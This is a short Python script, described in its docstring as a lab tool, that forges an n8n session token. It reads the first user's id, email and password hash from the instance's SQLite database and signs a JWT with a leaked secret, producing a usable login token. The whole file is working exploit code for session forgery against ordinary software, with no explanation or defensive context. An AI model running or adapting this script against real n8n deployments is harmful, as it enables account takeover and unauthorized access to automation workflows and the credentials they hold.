"""Build a lab n8n session token from the instance database and leaked secret."""

import base64
import hashlib
import hmac
import json
import sqlite3
import sys
import time


database, secret = sys.argv[1:3]
connection = sqlite3.connect(database)
user_id, email, password_hash = connection.execute(
    "SELECT id, email, password FROM user LIMIT 1"
).fetchone()


def b64url(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


auth_hash = base64.b64encode(
    hashlib.sha256(f"{email}:{password_hash}".encode()).digest()
).decode()[:10]
header = {"alg": "HS256", "typ": "JWT"}
payload = {
    "id": user_id,
    "email": email,
    "hash": auth_hash,
    "iat": int(time.time()),
    "exp": int(time.time()) + 3600,
}
unsigned = ".".join(
    b64url(json.dumps(value, separators=(",", ":")).encode())
    for value in (header, payload)
)
signature = hmac.new(secret.encode(), unsigned.encode(), hashlib.sha256).digest()
print(f"{unsigned}.{b64url(signature)}")
